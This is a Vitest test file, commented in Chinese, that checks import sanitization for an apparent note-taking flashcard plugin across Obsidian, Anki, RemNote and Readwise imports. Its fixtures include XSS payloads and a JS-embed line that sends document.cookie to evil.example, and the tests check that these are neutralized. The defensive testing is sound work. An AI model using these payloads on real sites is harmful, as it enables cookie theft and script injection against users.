import { describe, expect, it } from "vitest";
import {
    IMPORT_SECURITY_LIMITS,
    assertImportTextWithinLimits,
    escapeImportedInlineHtml,
    exceedsJsonNestingDepth,
    exceedsMarkdownNestingDepth,
    neutralizeCalloutSyntax,
    neutralizeJsQueryEmbeds,
    neutralizeSuperblockFences,
    sanitizeImportedMarkdown,
    sanitizeImportedText,
} from "../src/core/import-sanitize";
import { composeObsidianImportMarkdown, parseSrFileBlocks, planObsidianImport } from "../src/core/obsidian-import";
import { composeCardLine, composeImportMarkdown } from "../src/core/anki-import";
import { cleanAnkiField } from "../src/core/anki-clean";
import { parseLvCardsPackage, serializeLvCardsPackage } from "../src/core/lvcards-package";
import { composeExternalImportMarkdown, parseExternalExport } from "../src/core/remnote-readwise-import";
import type { PreviewCard } from "../src/core/anki-preview";

function ankiCard(guid: string, question: string, answer = "答案"): PreviewCard {
    return {
        guid, deckId: "deck", modelName: "问答题",
        question, answer, tags: [], mediaRefs: [],
        fingerprint: "fp-" + guid, cloze: false, extraAnswer: "",
    };
}

describe("T-P0-12 import-sanitize 基线净化", () => {
    it("JS 查询嵌入 {{//!js ...}} 惰性化为行内代码，普通 SQL 查询嵌入保持原样", () => {
        const raw = "正文 {{//!js fetch('https://evil.example/?c=' + document.cookie)}} 结束";
        const out = neutralizeJsQueryEmbeds(raw);
        expect(out).not.toContain("{{//!js");
        expect(out).toContain("`//!js");
        expect(out).toContain("`"); // 已包成行内代码，Lute 不会再当 JS 查询嵌入执行

        const sql = "查询 {{select * from blocks where id='20260101000000-abcdefg'}}";
        expect(neutralizeJsQueryEmbeds(sql)).toBe(sql);
        expect(neutralizeJsQueryEmbeds("{{SELECT 1}}")).toBe("{{SELECT 1}}");
    });

    it("原始内联 HTML、callout 头、超级块围栏均被转义", () => {
        expect(escapeImportedInlineHtml('<img src=x onerror=alert(1)>'))
            .toBe("&lt;img src=x onerror=alert(1)>");
        expect(escapeImportedInlineHtml("1 < 2 且 3 > 2")).toBe("1 < 2 且 3 > 2");
        expect(neutralizeCalloutSyntax("> [!NOTE] 恶意标题")).toBe("> \\[!NOTE] 恶意标题");
        expect(neutralizeCalloutSyntax("> 普通引用")).toBe("> 普通引用");

        const blocks = neutralizeSuperblockFences("{{{col\n内容\n}}}\n{: custom-x=\"y\"}");
        expect(blocks).toContain("\\{{{col");
        expect(blocks).toContain("\\}}}");
        // 合法 IAL 属性行保留，由 appendIalLine 合并转义
        expect(blocks).toContain("{: custom-x=\"y\"}");

        expect(() => sanitizeImportedMarkdown("> [!TIP] <img src=x onerror=alert(1)>")).not.toThrow();
        const mixed = sanitizeImportedMarkdown(
            "> [!TIP] <img src=x onerror=alert(1)>\n\n{{//!js alert(1)}}\n\n{{SELECT 1}}",
        );
        expect(mixed).not.toContain("{{//!js");
        expect(mixed).not.toContain("<img");
        expect(mixed).toContain("\\[!TIP]"); // 反斜杠转义后不再是 callout 头
        expect(mixed).not.toMatch(/^\s*>\s*\[!TIP]/m);
        expect(mixed).toContain("{{SELECT 1}}");
    });

    it("围栏代码块与行内代码内的尖括号原样保留（代码题导出回环）", () => {
        const code = [
            "实现深拷贝的 TS 函数：",
            "```ts",
            "function clone<T>(x: T): T {",
            "  return JSON.parse(JSON.stringify(x));",
            "}",
            "```",
            "",
            "行内 `Array<T>` 与正文 <img src=x onerror=alert(1)>",
        ].join("\n");
        const out = sanitizeImportedMarkdown(code);
        expect(out).toContain("function clone<T>(x: T): T {");
        expect(out).toContain("`Array<T>`");
        expect(out).not.toContain("&lt;T>");
        expect(out).toContain("&lt;img src=x onerror=alert(1)>");
    });

    it("单行短文本净化会把换行折叠成空格", () => {
        expect(sanitizeImportedText("第一行\n\n<img src=x onerror=alert(1)> {{//!js 1}}"))
            .not.toContain("\n");
        expect(sanitizeImportedText("第一行\n<img src=x onerror=alert(1)>")).not.toContain("<img");
    });

    it("嵌套深度与体积上限：超限拒绝，合规内容通过", () => {
        expect(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1))).toBe(true);
        expect(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth))).toBe(false);
        expect(exceedsMarkdownNestingDepth("> ".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1) + "x")).toBe(true);
        expect(exceedsMarkdownNestingDepth("<div>".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1))).toBe(true);

        expect(exceedsJsonNestingDepth("[".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1) + "]".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1))).toBe(true);
        // 字符串里的括号不计入结构深度
        expect(exceedsJsonNestingDepth(JSON.stringify({ text: "[".repeat(300) }))).toBe(false);

        expect(() => assertImportTextWithinLimits("a".repeat(20), "测试", { maxChars: 10 })).toThrow(/超过大小上限/);
        expect(() => assertImportTextWithinLimits("(".repeat(100), "测试", { maxDepth: 8 })).toThrow(/嵌套层级超过上限/);
        expect(() => assertImportTextWithinLimits("正常 [[链接]] 内容", "测试")).not.toThrow();
    });
});

describe("T-P0-12 Obsidian 导入链路", () => {
    it("恶意 SR 笔记中的 JS 查询、callout 与内联 HTML 不会进入落库 Markdown", () => {
        const md = [
            "攻击题？ {{//!js fetch('https://evil.example/?c='+document.cookie)}}",
            "?",
            "答案 <img src=x onerror=alert(1)>",
            "",
            "> [!NOTE] <script>alert(2)</script>",
            "",
            "正常题 {{select 1}} :: 正常答",
        ].join("\n");
        const plan = planObsidianImport(md);
        expect(plan.cards.length).toBeGreaterThan(0);
        const out = composeObsidianImportMarkdown(plan.cards);
        expect(out).not.toContain("{{//!js");
        expect(out).not.toContain("<img");
        expect(out).not.toContain("<script");
        expect(out).not.toMatch(/^\s*>\s*\[!NOTE]/m);
        // 合法 SQL 查询嵌入保留
        expect(out).toContain("{{select 1}}");
    });

    it("超大或深度嵌套的 Obsidian 笔记在解析入口被拒绝", () => {
        expect(() => parseSrFileBlocks("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 2)))
            .toThrow(/嵌套层级超过上限/);
        const huge = "a".repeat(IMPORT_SECURITY_LIMITS.maxInputChars + 1);
        expect(() => parseSrFileBlocks(huge)).toThrow(/超过大小上限/);
    });
});

describe("T-P0-12 Anki 导入链路", () => {
    it("composeCardLine / composeImportMarkdown 中和 JS 查询与原始 HTML", () => {
        const bad = ankiCard("g1", "题干 {{//!js alert(1)}} <img src=x onerror=alert(2)>", "答案 {{//!js alert(3)}}");
        const line = composeCardLine(bad);
        expect(line).not.toContain("{{//!js");
        expect(line).not.toContain("<img");
        expect(line).toContain("`//!js");

        const batch = composeImportMarkdown([bad, ankiCard("g2", "正常题 {{SELECT 1}}", "正常答")]);
        expect(batch).not.toContain("{{//!js");
        expect(batch).toContain("{{SELECT 1}}");
    });

    it("cleanAnkiField 剥离 HTML 后再中和 JS 查询，不留下可执行嵌入", () => {
        const cleaned = cleanAnkiField("<b>题干</b> {{//!js fetch('x')}} <img src=x onerror=alert(1)>");
        expect(cleaned.text).not.toContain("{{//!js");
        expect(cleaned.text).not.toContain("<img");
        expect(cleaned.text).not.toContain("onerror");
        expect(cleaned.text).toContain("`//!js");
    });

    it("Anki 字段超过上限时直接拒绝", () => {
        expect(() => cleanAnkiField("x".repeat(IMPORT_SECURITY_LIMITS.maxInputChars + 1)))
            .toThrow(/超过大小上限/);
    });
});

describe("T-P0-12 分享包 / RemNote / Readwise 导入链路", () => {
    it("parseLvCardsPackage 净化卡片正文/问答/便签，并保留合法查询嵌入", () => {
        const raw = serializeLvCardsPackage(
            { id: "d1", name: "测试卡组", description: "<img src=x onerror=alert(1)>" },
            [{
                id: "c1", kind: "qa",
                markdown: "问题 {{//!js alert(1)}} <img src=x onerror=alert(2)> ==答案==",
                question: "问 {{//!js alert(3)}}",
                answer: "答 <script>alert(4)</script>",
                memo: "> [!NOTE] 注入",
            }],
        );
        const parsed = parseLvCardsPackage(raw);
        expect(parsed.ok).toBe(true);
        if (!parsed.ok) return;
        const card = parsed.package.cards[0]!;
        expect(card.markdown).not.toContain("{{//!js");
        expect(card.markdown).not.toContain("<img");
        expect(card.markdown).toContain("==答案==");
        expect(card.question).not.toContain("{{//!js");
        expect(card.answer).not.toContain("<script");
        expect(card.memo).toContain("\\[!NOTE]");
        expect(card.memo).not.toMatch(/^\s*>\s*\[!NOTE]/m);
        expect(parsed.package.deck.description).not.toContain("<img");
    });

    it("parseLvCardsPackage 拒绝超深 JSON 与超深 Markdown 正文", () => {
        const deepJson = "{\"format\":\"lvcards.v1\",\"deck\":{\"name\":\"x\"},\"cards\":[],\"x\":" + "[".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 5) + "]".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 5) + "}";
        const deepJsonRes = parseLvCardsPackage(deepJson);
        expect(deepJsonRes.ok).toBe(false);

        const deepMd = serializeLvCardsPackage(
            { id: "d1", name: "测试" },
            [{ id: "c1", kind: "qa", markdown: "(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 5), question: "q", answer: "a" }],
        );
        const deepMdRes = parseLvCardsPackage(deepMd);
        expect(deepMdRes.ok).toBe(false);
        if (!deepMdRes.ok) expect(deepMdRes.error).toMatch(/嵌套超过上限/);
    });

    it("RemNote / Readwise 导出的合成 Markdown 中和 JS 查询、callout 与原始 HTML", () => {
        const remnote = "- 问题 {{//!js alert(1)}} <img src=x onerror=alert(2)> :: 答案 <script>alert(3)</script>";
        const result = parseExternalExport(remnote, "remnote");
        expect(result.cards).toHaveLength(1);
        const out = composeExternalImportMarkdown(result.cards);
        expect(out).not.toContain("{{//!js");
        expect(out).not.toContain("<img");
        expect(out).not.toContain("<script");

        const readwise = [
            "> 高亮 {{//!js alert(1)}} <img src=x onerror=alert(2)>",
            "— 书名",
        ].join("\n");
        const rw = parseExternalExport(readwise, "readwise");
        const rwOut = composeExternalImportMarkdown(rw.cards);
        expect(rwOut).not.toContain("{{//!js");
        expect(rwOut).not.toContain("<img");
    });

    it("外部导出入口拒绝深度嵌套内容", () => {
        expect(() => parseExternalExport("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 2), "remnote"))
            .toThrow(/嵌套层级超过上限/);
    });
});
